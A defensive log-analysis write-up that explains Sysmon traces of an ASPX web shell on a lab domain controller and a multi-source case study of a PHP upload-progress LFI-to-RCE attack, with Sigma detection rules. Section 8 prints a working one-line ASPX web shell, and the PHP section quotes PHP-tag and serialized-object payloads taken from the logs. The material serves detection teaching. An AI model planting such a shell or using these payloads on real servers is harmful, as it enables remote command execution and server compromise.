# Sysmon Log Explained — ASPX Web Shell on a Domain Controller

> Source log: `sysmon.txt` (SnapAttack lab, host `DC01.snapattack.labs`)
> Event type: **Sysmon Event ID 1 — Process Creation** (raw Windows EventLog XML)

---

## 1. The key chain

Every event in the log is the same parent → child relationship:

```
w3wp.exe  (IIS worker process, app pool "SimpleAspNetPool")
   └─► vbc.exe   (Visual Basic .NET command-line compiler)
         CommandLine: vbc.exe /noconfig @"...\Temporary ASP.NET Files\root\...\<random>.cmdline"
```

### The fields that matter

| Field | Value | Why it matters |
|---|---|---|
| `EventID` | 1 | Process creation |
| `Image` | `...\v4.0.30319\vbc.exe` | The **VB.NET compiler** is running |
| `CommandLine` | `vbc.exe /noconfig @"…Temporary ASP.NET Files\…\1e0tecjq.cmdline"` | Compiling a temp source stub |
| `ParentImage` | `C:\Windows\System32\inetsrv\w3wp.exe` | **IIS is the parent** |
| `ParentCommandLine` | `w3wp.exe -ap "SimpleAspNetPool" …` | Which IIS app pool |
| `User` / `ParentUser` | `IIS APPPOOL\SimpleAspNetPool` | Running as the **web-app identity** |
| `CurrentDirectory` | `c:\windows\system32\inetsrv\` | IIS working directory |
| `IntegrityLevel` | **High** | Elevated — matters for privilege escalation |
| `Computer` | `DC01.snapattack.labs` | **A Domain Controller running IIS** |
| `Hashes` | `MD5=C189…5586` | Same `vbc.exe` across all events |

---

## 2. What is actually happening

When an ASP.NET page containing inline code is requested **for the first time**, the ASP.NET
runtime **compiles it on the fly**: it writes a `.cmdline` source stub into
`Temporary ASP.NET Files` and invokes `csc.exe` (C#) or **`vbc.exe` (VB.NET)** to compile it into a
DLL.

So this `w3wp.exe → vbc.exe` chain is **the signature of an ASPX page being dynamically compiled and
executed**.

That is legitimate the *first* time a real page loads. It becomes a **web-shell indicator** when:

- it happens on a **stable production server** (no new code is being deployed), **and**
- it happens **repeatedly** — here there are **4 distinct compilations in ~1 second** (stub names
  `1e0tecjq`, `etboul4u`, `zy5abv01`, `4m5gsxr4`), each triggered by a web request.

An attacker drops an `.aspx` web shell into the IIS web root, then requests it → ASP.NET compiles it
→ `w3wp.exe` spawns `vbc.exe`.

> **MITRE ATT&CK:** T1505.003 — Server Software Component: Web Shell
> (initial access likely **T1190** — Exploit Public-Facing Application)

---

## 3. The red flags that make this bad, not benign

- **It is a Domain Controller running IIS.** DCs should not host web apps — a web shell here is
  near worst-case.
- **App-pool identity at High integrity.** `IIS APPPOOL\SimpleAspNetPool` typically holds
  `SeImpersonatePrivilege` → a classic **"Potato" privilege escalation to SYSTEM**. On a DC,
  SYSTEM = domain compromise.
- **A burst of compilations** from the web process in one second — not how normal page-warming looks.

---

## 4. Parsing note

The file has 16 lines but only **4 unique events** — each is duplicated 3–4 times in the export.
Tell them apart by `EventRecordID`: **55348, 55322, 55201, 55171** are the only distinct records
(each has a unique `.cmdline` stub name and `ProcessGuid`). When normalizing, **dedup on
`EventRecordID` or `ProcessGuid`**.

---

## 5. What to hunt for next (the real smoking gun)

This log only shows the **compile** step. To confirm a live web shell, pivot to what the app spawns
next:

- **`w3wp.exe` → `cmd.exe` / `powershell.exe` / `whoami` / `net.exe` / `net1.exe`** — the shell
  executing attacker commands. (More Sysmon EID 1 with `ParentImage = w3wp.exe`.)
- The **`.aspx` file** itself — Sysmon **EID 11 (FileCreate)** for new `.aspx` files under
  `C:\inetpub\wwwroot\…` written shortly before `15:21`.
- **Network** (Sysmon EID 3) from `w3wp.exe` to unusual destinations.
- Any **privilege-escalation** child process or token manipulation from the app-pool identity.

---

## 6. Detection logic to keep

```
Sysmon EventID = 1
  AND ParentImage ENDS WITH \w3wp.exe
  AND Image ENDS WITH \csc.exe OR \vbc.exe
```
→ triage as *possible ASPX web-shell compilation*. Baseline your real deploy windows to cut noise.
**Escalate immediately** if the same `w3wp.exe` also spawns `cmd`/`powershell` — that pairing is
high-fidelity web-shell activity.

### Sigma-style sketch
```yaml
title: Possible ASPX Web Shell - IIS Compiling Code
logsource: { product: windows, category: process_creation }
detection:
  selection:
    ParentImage|endswith: '\w3wp.exe'
    Image|endswith:
      - '\csc.exe'
      - '\vbc.exe'
  condition: selection
level: medium   # raise to high if w3wp also spawns cmd.exe/powershell.exe
tags: [attack.persistence, attack.t1505.003]
```

---

## 7. Bottom line

IIS (`w3wp.exe` / `SimpleAspNetPool`) is dynamically compiling VB.NET pages via `vbc.exe` on a
**Domain Controller** — the classic trace of an **ASPX web shell being executed (T1505.003)**. The
compile alone is suggestive; find a `w3wp → cmd/powershell` child or a freshly dropped `.aspx` and
you have confirmed it.

---

## 8. The vulnerability explained — how an ASPX web shell works

![ASPX web shell attack chain and where Sysmon sees it](webshell-images/webshell-chain.png)

### What the "vulnerability" actually is
A **web shell** is not a single CVE — it is a **persistence + remote-code-execution technique**
(ATT&CK **T1505.003**). The *vulnerability* is whatever lets an attacker **write a file into the IIS
web root** in the first place: an insecure upload form, a deserialization or path-traversal bug, an
unpatched application CVE, or simply stolen admin/FTP/SMB credentials. Once a single `.aspx` file
lands in `C:\inetpub\wwwroot\`, the web server itself becomes the attacker's command prompt.

### Why ASPX makes it so powerful
IIS/ASP.NET will **compile and execute any `.aspx` page on request** — using the same
`w3wp.exe → csc.exe/vbc.exe` machinery you see in this log. The attacker doesn't need to install
anything; the page's inline `<% … %>` code runs with the **privileges of the IIS application pool**.
A one-line shell is enough:

```aspx
<%@ Page Language="VB" %>
<% Response.Write(CreateObject("WScript.Shell").Exec("cmd /c " & Request("cmd")).StdOut.ReadAll()) %>
```

Requesting `shell.aspx?cmd=whoami` now runs `whoami` on the server and returns the output in the
browser.

### The attack chain (matching the diagram)
1. **Exploit the public-facing app (T1190)** — abuse an upload/RCE flaw or stolen creds to drop a file.
2. **Plant the web shell (T1505.003)** — `shell.aspx` is written into the web root → **Sysmon EID 11**.
3. **Request the shell** — a simple HTTP GET/POST → visible in **IIS access logs**.
4. **ASP.NET compiles the page** — `w3wp.exe → vbc.exe/csc.exe` → **Sysmon EID 1** *(this log)*.
5. **The shell runs commands** — `w3wp.exe → cmd.exe/powershell.exe` → **Sysmon EID 1**, the
   highest-fidelity tell (**T1059**).
6. **Privilege escalation to SYSTEM** — the app-pool identity usually holds
   `SeImpersonatePrivilege`, enabling a **"Potato" attack** to become **SYSTEM**. Because this host is
   a **Domain Controller**, SYSTEM there equals **full domain compromise**.

### Why it is dangerous *and* stealthy
- It rides **trusted, signed Windows binaries** (`w3wp.exe`, `vbc.exe`, `cmd.exe`) — no malware file to
  flag.
- It survives reboots as long as the `.aspx` file remains — **persistence for free**.
- It inherits the web server's network exposure — reachable from the internet.

### How to fix / prevent (root cause, not just detection)
- **Patch** the vulnerable application and **remove the dropped `.aspx`** file.
- **Never run IIS on a Domain Controller** — separate web workloads onto a hardened, isolated host.
- **Lock down the app-pool identity** — least privilege; remove `SeImpersonatePrivilege` where
  possible; consider virtual-account isolation.
- **Make the web root non-writable** by the web process; validate and sandbox all uploads.
- **Alert** on the two Sysmon tells above — `w3wp → csc/vbc` and especially `w3wp → cmd/powershell`.

---

---

# Case Study — `php2shell`: PHP Inline Code Execution → RCE (multi-source log analysis)

> Dataset: `splunk/attack_data` → `datasets/emerging_threats/php2shell`
> ATT&CK: **T1059.004** (Unix shell) · **T1059.003** (Windows cmd) · related **T1505.003** / **T1190**
> Logs saved locally to `D:\Log Analysis_Practise\php2shell\`

This is a great dataset because the **same attack is recorded across many log sources at once** —
network (Zeek, Suricata), host (auditd, Linux-Sysmon, Windows-Sysmon), and app/server
(Apache, Nginx/PHP-FPM). Learning to **correlate** them is the whole skill.

![php2shell attack chain and which log sees each step](php2shell-images/php2shell-chain.png)

### How to read the diagram
The **top row** is the attack moving left-to-right: the attacker crafts a malicious multipart upload,
delivers it over HTTP, and reaches the PHP web app. The **middle band** is what happens *inside the
server* — the four-step LFI-to-RCE chain (inject → win the race → LFI include → shell). The **bottom
band** is the defender's view: **each log source only witnesses part of the attack**, and the power
comes from stitching them together.

- **Step 1 (Delivery)** is visible only at the **network** layer (Zeek/Suricata) — the payload rides
  in the upload *filename* and the `PHP_SESSION_UPLOAD_PROGRESS` field.
- **Step 3 (Race)** leaks into **app/server** logs as segfaults and memory-exhaustion errors — easy to
  dismiss as reliability noise unless you connect it to the payloads.
- **Step 5 (RCE)** is caught on the **host** by auditd and Sysmon — the web process spawning a shell.
- The **correlation callout** at the bottom is the whole lesson: the *same* `src_ip → victim` appears
  in the network payload **and** the host execution within the **same second** → that cross-layer
  match is what upgrades "suspicious filename" to **confirmed remote code execution**.

## 9.1 The attack in one paragraph

An external attacker (`198.51.100.3`) targets a PHP web app (`10.3.10.249`). They abuse PHP's
**`PHP_SESSION_UPLOAD_PROGRESS`** feature to smuggle attacker-controlled data (PHP code / a
serialized PHP object) into a **session file on disk**, then combine it with a **Local File Inclusion
(LFI)** to make PHP execute it — achieving **remote code execution** as the web-server user
(`www-data`, uid 33). The proof-of-concept command is `id > /var/tmp/rce_proof.txt`.

### Why `PHP_SESSION_UPLOAD_PROGRESS` is the trick
- If `session.upload_progress.enabled` is on and a multipart POST contains a field named
  `PHP_SESSION_UPLOAD_PROGRESS`, PHP **writes progress data — including attacker-controlled values —
  into the session file** `/var/lib/php/sessions/sess_<PHPSESSID>`.
- The attacker sets the `PHPSESSID` cookie, so they **know and control the session filename**.
- They inject PHP code or a serialized object into that file, then use an **LFI** to `include()` it →
  deserialization / code execution → RCE.
- The session file is deleted when the upload finishes, so the attacker sends a **huge POST body** and
  many requests to **win the race** and keep the file on disk — which is why you also see
  oversized bodies, segfaults, and memory-exhaustion errors.

## 9.2 Source-by-source breakdown

### A. Network — delivery (Zeek `http.log`, Suricata `fileinfo`)
The payload is hidden in the **multipart upload filename**:

```
# php_tag_filename.log  (raw PHP tags in the filename)
orig_filenames: ["<?php echo '___START___'; system('id'); echo '___END___';?>"]
Cookie: PHPSESSID=reruna202610210001
form-data; name="PHP_SESSION_UPLOAD_PROGRESS"

# php_upload_progress.log  (PHP object-injection payload in the filename)
orig_filenames: ["x|O:4:\"Evil\":1:{s:3:\"cmd\";s:32:\"id > /var/tmp/rce_proof.txt 2>&1\";}"]

# suricata.log line 3 / zeek_large_post_body.log  (the race-winning body)
POST /index.php  Content-Length: 4843089   # ~4.8 MB body
```
**What to look for:** `<?php` tags or PHP-serialized markers (`O:4:"…"`, `s:3:"cmd"`) inside
Zeek `orig_filenames` / Suricata `fileinfo.filename`; the `PHP_SESSION_UPLOAD_PROGRESS` form field;
abnormally **large POST bodies** to a PHP endpoint.

### B. Host (Linux) — execution (auditd `audit.log`)
This is the **confirmation** that the web server actually ran commands. Decode the `proctitle` hex:

```
proctitle 7368002D63002D2D006964                      → sh -c -- id
proctitle 7368...6964203E202F7661722F746D702F...txt   → sh -c -- id > /var/tmp/rce_proof.txt 2>&1
EXECVE argc=4 a0="sh" a1="-c" a2="--" a3="id"
SYSCALL ... ppid=1694 comm="sh" exe="/usr/bin/dash" uid=33 (www-data)
            ppid is apache2 / php-fpm pool "php2shell"
key="unauthedfileaccess_system"  exit=-13 (EACCES)   # audit rule catching unauthorized file reads
```
**The smoking gun:** a **web-server process (`apache2` / `php-fpm`, uid 33) spawning `sh`/`dash`**.
A web daemon should never be the parent of a shell.

### C. Host (Linux) — Linux-Sysmon `inline_php_exec_linux.log`
Shows **`php` run with inline code** and shell recon:
```
Image=/opt/php2shell/.../php   CommandLine: php -r 'trigger_error(...)'
ParentImage=/usr/bin/bash      CommandLine: bash -c '... php -r ... ; sudo grep ... ; sed -n ...'
```
**What to look for:** `php -r` (inline execution) and `php` whose parent/child is a shell.

### D. Host (Windows) — `inline_php_exec_windows.log` (Sysmon EID 1)
The Windows equivalent (XAMPP):
```
Image: C:\xampp\php\php.exe   CommandLine: "php.exe" -r "echo "php cli""
```
**What to look for:** `php.exe -r …`, or `php.exe` spawning `cmd.exe`/`powershell.exe`.

### E. App/server — instability artifacts (secondary signals)
```
# apache_segfault_error.log
AH00051: child pid 525540 exit signal Segmentation fault (11)        # exploit crashes the worker

# memory_exhaustion_error.log (Nginx + PHP-FPM)
PHP Fatal error: Allowed memory size of 33554432 bytes exhausted (tried to allocate 67108896 bytes)
```
These aren't the attack itself — they're **side effects** of hammering the PHP engine with huge
bodies / malformed includes. On their own they look like reliability issues; **next to the network
payloads they corroborate active exploitation.**

## 9.3 Correlation timeline (how a hunter stitches it together)

| Time (UTC-4) | Source | Observation |
|---|---|---|
| 19:57:24 | Zeek / Suricata | POST `/index.php`, filename = `<?php … system('id') …?>` |
| 19:57:40 | Zeek / Suricata | POST `/app/upload.php`, filename = `x\|O:4:"Evil":{cmd: id > …}` |
| ~19:57:24 | auditd | `apache2` (uid 33) → `sh -c -- id` |
| ~19:57:40 | auditd | `php-fpm pool php2shell` → `sh -c -- id > /var/tmp/rce_proof.txt` |
| later | Apache/Nginx | segfault + PHP memory-exhaustion fatals (race attempts) |

Same `src_ip` → same victim → network payload **and** host execution within the **same second** =
confirmed RCE, not a false positive.

## 9.4 Detection logic (per source)

```
# Network (Zeek http)
orig_filenames matches  (?i)(<\?php|O:\d+:"|PHP_SESSION_UPLOAD_PROGRESS)
OR request_body_len > 1_000_000  to a *.php endpoint

# Host — Linux (auditd / Linux-Sysmon)
EXECVE where comm in (sh,bash,dash)  AND  parent exe in (apache2, php-fpm*, nginx)
OR  php run with the  -r  flag

# Host — Windows (Sysmon EID 1)
Image endswith \php.exe AND (CommandLine contains ' -r ' OR child is cmd.exe/powershell.exe)
```

## 9.5 Key takeaways
- **One attack, many witnesses.** The network logs show *delivery*, auditd/Sysmon show *execution*,
  server logs show *instability*. Confidence comes from **correlating**, not from any single line.
- The **highest-fidelity signal** is universal: a **web/PHP process becoming the parent of a shell**
  (`apache2/php-fpm → sh`, or `php.exe → cmd`). Build that detection first.
- `PHP_SESSION_UPLOAD_PROGRESS` + oversized POST bodies + an LFI = a classic **LFI-to-RCE** chain;
  the filename and session-field artifacts are your earliest, cheapest catch.
- **Harden:** disable `session.upload_progress`, patch the LFI, disable dangerous PHP funcs
  (`system`, `exec`), and never let the web user write to session/includable paths.

## 9.6 Sigma rules for this attack

Ready-to-use detections live in `D:\Log Analysis_Practise\php2shell\sigma\`:

| File | Layer | Catches | Fidelity |
|---|---|---|---|
| `01_network_php_payload_in_upload.yml` | Zeek http | `<?php` / `O:4:"…"` / `PHP_SESSION_UPLOAD_PROGRESS` in upload | **high** |
| `02_linux_webproc_spawns_shell.yml` | auditd / Linux-Sysmon | `apache2`/`php-fpm` → `sh`/`bash`/`dash` | **critical** |
| `03_php_inline_code_execution.yml` | Sysmon (Linux+Win) | `php -r …`, or `php → cmd/shell` | **high** |
| `04_php_engine_instability.yml` | Apache/Nginx error | segfault / memory exhaustion (corroborating) | **low** |

Convert them to your SIEM's query language with `pySigma` (e.g.
`sigma convert -t splunk -p sysmon 02_linux_webproc_spawns_shell.yml`). Rule **02** is the one to
deploy first — it is the layer-independent smoking gun.

---

*Educational / defensive reference. Analyze only logs you are authorized to review.*
